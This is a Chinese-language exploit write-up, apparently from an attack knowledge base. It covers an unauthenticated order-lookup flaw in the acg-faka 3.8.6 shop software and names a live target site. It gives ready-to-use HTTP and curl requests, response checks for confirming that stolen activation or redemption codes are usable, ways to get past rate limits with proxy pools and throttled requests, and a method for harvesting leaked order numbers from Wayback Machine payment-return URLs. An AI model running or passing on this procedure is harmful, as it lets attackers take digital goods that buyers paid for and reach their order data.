# acg-faka 3.8.6 /user/api/index/query：免登录按 18 位订单号读整单并回吐 secret

## 0. 指纹与版本
- Cookie 名 `ACG-SHOP`；路由 `/user/api/<Controller>/<action>`（驼峰 action）；查单页 `/user/index/query`；前台主题 Haocang（`hc-*` CSS、`Pay.trade(...)` JS）。
- 本次目标版本：**acg-faka 3.8.6**。
- 拦截器：`app/Controller/User/Api/Index.php` 类注解 `#[Interceptor([Waf::class, UserVisitor::class])]`。`UserVisitor` 只做访客识别，**不是登录墙** → 该控制器下 `commodity/commodityDetail/card/valuation/stock/pay/query/secret/data` 全部为免登录设计。

## 1. 前置条件
- 无需账号、Cookie、Token、验证码，公网可直接访问。
- 一个**存在的 18 位纯数字订单号**（站点侧即买家可见的 `trade_no`）。来源优先级：Wayback 归档的 Epay 支付回跳 URL（`out_trade_no=/tradeNo=/trade_no=` 后 18 位，且带 `trade_status=TRADE_SUCCESS` 的为已支付单）> 订单确认页/客服工单/晒单截图。
- 订单 `status==1`（已支付）且 `password` 为空（未设查单密码）→ `secret` 不剥离，直接明文下发。

## 2. 请求（照抄）

```http
POST /user/api/index/query HTTP/1.1
Host: <TARGET>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

keywords=<18位订单号>&page=1&limit=10
```

```bash
curl -sk 'https://<TARGET>/user/api/index/query' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'keywords=<18位订单号>' --data 'page=1&limit=10'
```

## 3. 命中回显（字段结构，值已脱敏）

未支付单（`status=0`，只读到订单、无 secret）：

```json
{"code":200,"msg":"success","data":{"list":[{"id":52115,"trade_no":"625196988450023685",
 "amount":"8.8","pay_id":17,"status":0,
 "pay":{"name":"<支付方式>"},
 "commodity":{"name":"<商品名>"},
 "create_time":"2026-11-10 01:36:34"}],"total":1}}
```

已支付且未设查单密码的单（`status=1`，`secret` 明文）：

```json
{"code":200,"data":{"list":[{"id":<自增id>,"trade_no":"<18位>",
 "secret":"<REDACTED>",
 "password":null,"amount":3,"pay_id":4,"commodity_id":2,
 "create_time":"2026-01-15 11:20:39","pay_time":"2026-01-15 11:21:03",
 "delivery_status":1,"status":1,
 "commodity":{"name":"<商品名>"},
 "leave_message":"<上游兑换/激活地址与使用说明>"}],"total":1}}
```

`secret` 即交付物：UUID 型激活码 或 `AWCC-XXXX-XXXX-XXXX-XXXX` 型兑换码；`leave_message` 给上游兑换/激活地址。

## 4. 判据与阴性对照

| 输入 / 响应 | 含义 |
|---|---|
| `keywords=<存在单号>` → `code:200` 且 `list[0].trade_no` 回显该单号 | 接口成立（无归属校验） |
| 命中且 `status:1`、`password:null`、`secret` 非空 | **凭证到手，可直接使用** |
| `password:true` / `secret` 缺失 | 设了查单密码，该单放弃，换单 |
| `keywords=<末位+1>` → `{"code":200,"data":{"list":[],"total":0}}` | 阴性对照：精确匹配，无通配伪造 |
| `keywords=nonexistent-contact@example.invalid` → `{"code":0,"msg":"请使用18位订单号查询"}` | 本站已关闭 `contact`（联系方式）查单分支，只吃 18 位 |
| `keywords=`（空）/ `keywords=-` → `{"code":0,"msg":"无数据"}` | 参数校验分支 |
| `{"code":0,"msg":"请求过于频繁，请稍后再试"}` | 触发限流，立刻停 |
| `{"code":0,"msg":"验证码错误"}` | 该站叠加了图形验证码（非本目标行为），此路在该站不通 |

「确实缺少归属校验」的交叉验证：同一份订单，匿名 `POST /user/api/purchaseRecord/data` 回 `{"code":0,"msg":"当前页面会话失效"}`（需登录），而 `query` 能取到 → 漏放的是 `query`。

## 5. 源码判据（lizhipay/acg-faka，main，`app/Controller/User/Api/Index.php::query()`）

```php
$keywords = trim((string)$this->request->post("keywords", flags: Filter::NORMAL));
if (Throttle::tooMany("query:ip:" . Client::getAddress(), 30, 600))
    throw new JSONException("请求过于频繁，请稍后再试");
$get->setColumn('id','trade_no','sku','secret','user_id','password','amount', ...);
if (preg_match('/^\d{18}$/', $keywords))      $builder->where("trade_no", $keywords);
else                                          $builder->whereIn("contact", $keywordsCandidates);
// 出口处理
foreach (...) {
    if ($item->password != null) { $item->password = true; unset($item->secret); }
    else if ($item->status == 1) { /* 保留 secret，明文下发 */ }
}
```

要点：
- `where("trade_no", ...)` 后面**没有** `where("user_id", <当前用户>)`，也没有 session 比对 → 凭单号即读。
- `secret` 与 `password` 同口径处理，但**只判 `password` 是否为空 + `status==1`**，未验证请求者归属 → 已支付未设密码的单直接回吐凭证。
- `setColumn` 含 `secret/contact/user_id/password`，响应里会一并带出 `contact`、`user_id`（匿名买家订单 `user_id:0`）。

## 6. 限流与风控
- `query:ip` **30 次/600s**；单号维度在 `secret` 接口另有限制（8 次/600s）。
- 软 WAF：约 4–6 次连发后直接断 TLS，需降速（≥1.5–20s/请求）。
- **不采信 `X-Forwarded-For`** → 伪造 IP 头绕不过限流，只能换真实出口（代理池）。
- 18 位单号空间 10^18，**不可枚举**（旧版 `mt_rand(100,999)+date('ymdHis')+mt_rand(100,999)` 只是把已知时间附近的窗口缩到 ~81 万/秒，仍受限于限流）。本接口的杀伤力全部来自「单号已泄露」，不来自暴力。

## 7. 失败常见原因
1. **没有单号**：这是唯一硬前提。先去扒 Wayback CDX 的 Epay return_url（流程见 id=1128）。
2. 单号不存在/已删除 → `{"code":0,"msg":"无数据"}` 或 `list:[]`；别当成接口不通。
3. 订单未支付 → 有订单无 `secret`。
4. 订单设了查单密码 → `password:true`。
5. 目标站版本叠加了 captcha → `验证码错误`，转 `/user/api/index/secret`（`tradeNo` 参数）或其它泄露面。
6. `--noproxy '*'` 直连回 000（CF 前置 + 源站出口限制），必须走平台记录代理；判定只看 JSON `code`。
7. 参数名写错不报错：`query` 是 **`keywords`**，`secret` 是 **`tradeNo`**，`card` 是 **`item_id`**。传错统一回「未查询到相关信息 / 无数据」，不要据此下「参数无关」的结论。

## 8. 与既有条目的关系（查重结论）
- **id=150**（acg-faka 免登录 API 访问控制模型）在 ② 段对 `query` 的结论是「按 contact 可查单，但实测目标服务端强制图形验证码 → 此路不通」。本条是**该判定的反例**：holy-card.com（3.8.6）上 `query` 无任何验证码，且站点已关闭 contact 分支、只吃 18 位精确单号，匿名即可读整单并回吐 `secret`。→ 打新目标时两条都要试：带/不带 `captcha`、18 位单号/联系方式两种输入。
- **id=1128**（`/user/api/index/secret` + Wayback Epay 单号收割）是本条的**上游**：负责「单号从哪来」和 `secret` 接口取货；本条负责 `query` 这一路（字段更全、且部分站点无验证码）。
- 复用顺序：指纹 → 扒 Wayback 单号 → 先 `secret`（限流更细但字段少）→ 再 `query`（拿 order id/金额/支付时间，便于交叉验证与挑单）。